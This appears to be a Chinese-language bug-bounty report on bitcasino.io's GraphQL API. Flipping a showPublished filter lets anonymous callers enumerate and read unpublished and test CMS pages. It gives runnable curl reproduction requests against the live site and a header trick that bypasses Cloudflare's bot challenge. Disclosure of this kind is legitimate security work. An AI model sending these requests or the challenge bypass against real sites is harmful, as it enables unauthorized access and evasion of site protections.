# bitcasino.io content.pages 匿名读未发布/草稿页（showPublished 发布门由调用方控制）

## 一、一句话结论

`content.pages` 的 `ContentPageConnectionFilter.showPublished` 名义上是「发布状态」过滤，实际是**调用方完全可控的开关**：

| filter | 结果 |
|---|---|
| `showPublished:false`（或省略该键） | `totalCount=56`（仅已发布） |
| `showPublished:true` | `totalCount=136`（多出 80 条 internal-/test-/vip-/promotion-on-top-old 等未发布、草稿、测试页） |
| `showPublished:"true"`（字符串投布尔位） | 同上，136 条（布尔强转，字符串也可绕过） |

并且可**按 handle 逐页读取未发布页的完整 HTML 正文**（同 handle 在 false/缺省下 `totalCount=0`）。

## 二、前置条件

1. 零账号 / 零 Cookie / 零 Authorization。
2. **必须使用 h2c 免挑战信道**（普通请求会被 Cloudflare managed challenge 拦成 403 + `Just a moment`）：
   `--http1.1 --noproxy '*' -H 'Connection: Upgrade' -H 'Upgrade: h2c'`
3. `curl --noproxy '*'` 直连 CF anycast（走本机 mitm 代理会改写响应）。
4. 串行、间隔 ≥3s；h2c 偶发被 challenge 接管，需按特征重试。

## 三、复现步骤

### 0) 信道校准（同批必做，排除 403 challenge 假阴性）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --http1.1 --noproxy '*' -k -A "$UA" \
  -H 'Connection: Upgrade' -H 'Upgrade: h2c' -H 'Content-Type: application/json' \
  -X POST https://bitcasino.io/graphql \
  -d '{"query":"query{userManagement{cognitoConf(site:\"bitcasino\"){clientId domain}}}"}'
```
命中：`200 / 142B`，回 `clientId` + `domain`。
失败：`403` + 体积 5839~5882B + 响应头 `Server-Timing: chlray` + 正文含 `<title>Just a moment` ⇒ 被 challenge 接管，**丢弃该样本，重试**。

### 1) 基线（发布门默认生效）
```bash
cat > req.json <<'EOF'
{"query":"query P($f:ContentPageConnectionFilter!){content{id pages(filter:$f){totalCount edges{node{id name handle sectionHandle title paths link __typename}}}}}",
 "variables":{"f":{"site":"bitcasino","language":"en","section":"site-blocks","showPublished":false}}}
EOF
curl -sS --http1.1 --noproxy '*' -k -A "$UA" \
  -H 'Connection: Upgrade' -H 'Upgrade: h2c' -H 'Content-Type: application/json' \
  -X POST https://bitcasino.io/graphql --data-binary @req.json
```
命中：`200 / 11962B`，`totalCount=56`，`edges=56`。

### 2) 翻转（单布尔入参）
把 `showPublished` 改成 `true`，其余逐字节不变：
命中：`200 / 30298B`，`totalCount=136`，`edges=136`。
集合关系：`P(false) ⊂ P(true)`，`P(false)` 独有 0 条，`P(true)` 新增 80 条 handle。
新增样本（节选）：
`internal-bitcoin-predictor-title`、`internal-bitcoin-predictor-info`、
`2021-11-01-bitcoin-predictor-title` … `2023-12-05-predictor-test-title`（各期测试页）、
`btc-prediction-test-mc-title/info`、`test-bitcoin-prediction-title/info`、
`promotion-on-top-old`、`security-incident-28th-of-september-2019`、
`deposit-agents-hkd/inr`、`vip-managers`、`vip-manager`、`vip-invitations`、`vip-offers`、`vip-seo`、
`loyalty-vip-cashback`、`affiliate-program`、`affiliate-program-commissions`、`ab-test-main-banner-description/-2`

### 3) 单页正文（证明是真内容，不只是计数放量）
```json
{"query":"query P($f:ContentPageConnectionFilter!){content{id pages(filter:$f){totalCount edges{node{id name handle sectionHandle mainBlock mainBlockPlainText}}}}}",
 "variables":{"f":{"site":"bitcasino","language":"en","handle":"internal-bitcoin-predictor-info","showPublished":true}}}
```
命中：`200 / 5960B`，`node.mainBlock` 为完整 HTML（含 `€200 in BTC into your Bitcoin wallet`、YOLO Bitcoin prediction competition 等文案），`mainBlockPlainText` 可读。
同 handle 但 `showPublished:false` 或省略该键 → `200 / 114B`，`{"totalCount":0,"edges":[]}`（两者逐字节同形）。

### 4) 其他入参维度（判据灵敏度与边界）
| 变体 | 结果 | 含义 |
|---|---|---|
| `optedIn:true` / `optedIn:false` | 均 `200/11962B` 与基线逐字节同形 | 该入参对匿名读面零效果 |
| `showPublished:"true"`（字符串） | `200/30298B`、136 条，节点字段与布尔 true 一致 | 布尔强转，字符串同样绕过 |
| 去掉 `section`，或 `section:"popup-notifications"/"tournament"` 配 true | `500 / 2B {}` | 结构性拒绝，**不可当阴性判据** |
| 追加未知键 `zzqqBogusField` | `500 / 2B {}` | 判据灵敏度正控通过 |

## 四、判据表

| 观测 | 结论 |
|---|---|
| false/缺省 56 条 vs true 136 条，且 false 集合 ⊆ true 集合 | 发布状态门可被调用方翻转（主判据） |
| 未发布 handle 在 true 下 mainBlock 非空、在 false 下 totalCount=0 | 是真内容泄露，不只是计数 |
| 字符串 `"true"` 等效布尔 | 门未做类型严格化，绕过面更宽 |
| true/false 结果相同 | 本判定不成立（需复核） |
| 403 + `<title>Just a moment` | CF challenge 假阴性，不是"接口关闭" |

## 五、影响定级依据（low，不夸大）

泄露内容为营销/运营 CMS 页面正文（测试页、VIP 招募页、2019 安全事件说明、充值代理落地页），**不含 PII / 凭据 / 资金数据 / 后台功能**。
136 条 handle 中零 `admin`/`backoffice`/`operator`/`staff` 命中 ⇒ 不构成后台文案泄露。
成立的是「未发布内容对匿名可见 + 可全量枚举 draft handle + 可逐页取 HTML」的发布状态访问控制缺口。

## 六、证伪条件

- `showPublished:true` 与 false/缺省返回相同 `totalCount` 与 `edges`；
- 未发布 handle 在 `showPublished:true` 下仍返回空 `edges` / 空 `mainBlock`；
- 出现上述任一，本判定需复核。

## 七、失败时的常见原因

1. **403 + Just a moment** → 没加 h2c 头，或该次被 challenge 接管；重试（本批 12 发中已剔除此类样本）。
2. **走了本机 mitm 代理** → 响应形态被改写；必须 `--noproxy '*'`。
3. **用了 `--http2`** → 该旁路依赖 `--http1.1` + `Connection: Upgrade` + `Upgrade: h2c` 三件套。
4. **把 500/2B `{}` 当"被拦截"** → 那是结构性拒绝（filter 组合不合 schema），不是鉴权门。
5. **变量名/类型写错**（如 `section` 放在 variables 外层）→ 500，需对照正文文档逐字。